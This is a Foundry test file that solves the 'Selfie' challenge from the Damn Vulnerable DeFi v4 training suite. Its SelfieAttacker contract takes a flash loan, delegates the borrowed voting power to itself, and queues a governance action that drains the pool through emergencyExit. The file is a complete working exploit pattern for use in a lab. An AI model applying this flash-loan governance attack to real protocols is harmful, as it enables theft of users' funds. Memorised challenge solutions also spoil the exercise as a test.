// SPDX-License-Identifier: MIT
// Damn Vulnerable DeFi v4 (https://damnvulnerabledefi.xyz)
pragma solidity =0.8.25;

import {Test, console} from "forge-std/Test.sol";
import {DamnValuableVotes} from "../../src/DamnValuableVotes.sol";
import {SimpleGovernance} from "../../src/selfie/SimpleGovernance.sol";
import {SelfiePool} from "../../src/selfie/SelfiePool.sol";
import {IERC3156FlashBorrower} from "@openzeppelin/contracts/interfaces/IERC3156FlashBorrower.sol";

/// @dev Attacker contract that abuses flash loan + governance to drain the pool
contract SelfieAttacker is IERC3156FlashBorrower {
    SelfiePool public immutable pool;
    SimpleGovernance public immutable governance;
    DamnValuableVotes public immutable token;
    address public immutable recovery;

    uint256 public actionId;

    bytes32 private constant CALLBACK_SUCCESS = keccak256("ERC3156FlashBorrower.onFlashLoan");

    constructor(SelfiePool _pool, SimpleGovernance _governance, DamnValuableVotes _token, address _recovery) {
        pool = _pool;
        governance = _governance;
        token = _token;
        recovery = _recovery;
    }

    /// @notice Called by player to kick off the whole attack
    function initiateAttack() external {
        uint256 amount = token.balanceOf(address(pool));
        // Take a flash loan of the entire pool balance
        pool.flashLoan(this, address(token), amount, bytes(""));
    }

    /// @notice IERC3156FlashBorrower callback
    function onFlashLoan(
        address,        /* initiator */
        address _token,
        uint256 amount,
        uint256,        /* fee (zero here) */
        bytes calldata  /* data */
    ) external override returns (bytes32) {
        require(msg.sender == address(pool), "Not pool");
        require(_token == address(token), "Wrong token");

        // While we temporarily hold all the tokens, delegate votes to ourselves
        token.delegate(address(this));

        // Now we have > 50% of total supply in voting power, so we can queue a governance action
        bytes memory data = abi.encodeWithSelector(SelfiePool.emergencyExit.selector, recovery);
        actionId = governance.queueAction(address(pool), 0, data);

        // Approve the pool to pull the borrowed tokens back to repay the flash loan
        token.approve(address(pool), amount);

        return CALLBACK_SUCCESS;
    }
}

contract SelfieChallenge is Test {
    address deployer = makeAddr("deployer");
    address player = makeAddr("player");
    address recovery = makeAddr("recovery");

    uint256 constant TOKEN_INITIAL_SUPPLY = 2_000_000e18;
    uint256 constant TOKENS_IN_POOL = 1_500_000e18;

    DamnValuableVotes token;
    SimpleGovernance governance;
    SelfiePool pool;

    modifier checkSolvedByPlayer() {
        vm.startPrank(player, player);
        _;
        vm.stopPrank();
        _isSolved();
    }

    /**
     * SETS UP CHALLENGE - DO NOT TOUCH
     */
    function setUp() public {
        startHoax(deployer);

        // Deploy token
        token = new DamnValuableVotes(TOKEN_INITIAL_SUPPLY);

        // Deploy governance contract
        governance = new SimpleGovernance(token);

        // Deploy pool
        pool = new SelfiePool(token, governance);

        // Fund the pool
        token.transfer(address(pool), TOKENS_IN_POOL);

        vm.stopPrank();
    }

    /**
     * VALIDATES INITIAL CONDITIONS - DO NOT TOUCH
     */
    function test_assertInitialState() public view {
        assertEq(address(pool.token()), address(token));
        assertEq(address(pool.governance()), address(governance));
        assertEq(token.balanceOf(address(pool)), TOKENS_IN_POOL);
        assertEq(pool.maxFlashLoan(address(token)), TOKENS_IN_POOL);
        assertEq(pool.flashFee(address(token), 0), 0);
    }

    /**
     * CODE YOUR SOLUTION HERE
     */
    function test_selfie() public checkSolvedByPlayer {
        // Deploy attacker contract as player
        SelfieAttacker attacker = new SelfieAttacker(pool, governance, token, recovery);

        // 1) Use flash loan to get temporary voting power and queue malicious governance action
        attacker.initiateAttack();

        // 2) Fast-forward time past the governance delay
        uint256 delay = governance.getActionDelay();
        vm.warp(block.timestamp + delay + 1);

        // 3) Execute the queued action, which calls pool.emergencyExit(recovery)
        governance.executeAction(attacker.actionId());
    }

    /**
     * CHECKS SUCCESS CONDITIONS - DO NOT TOUCH
     */
    function _isSolved() private view {
        // Player has taken all tokens from the pool
        assertEq(token.balanceOf(address(pool)), 0, "Pool still has tokens");
        assertEq(token.balanceOf(recovery), TOKENS_IN_POOL, "Not enough tokens in recovery account");
    }
}
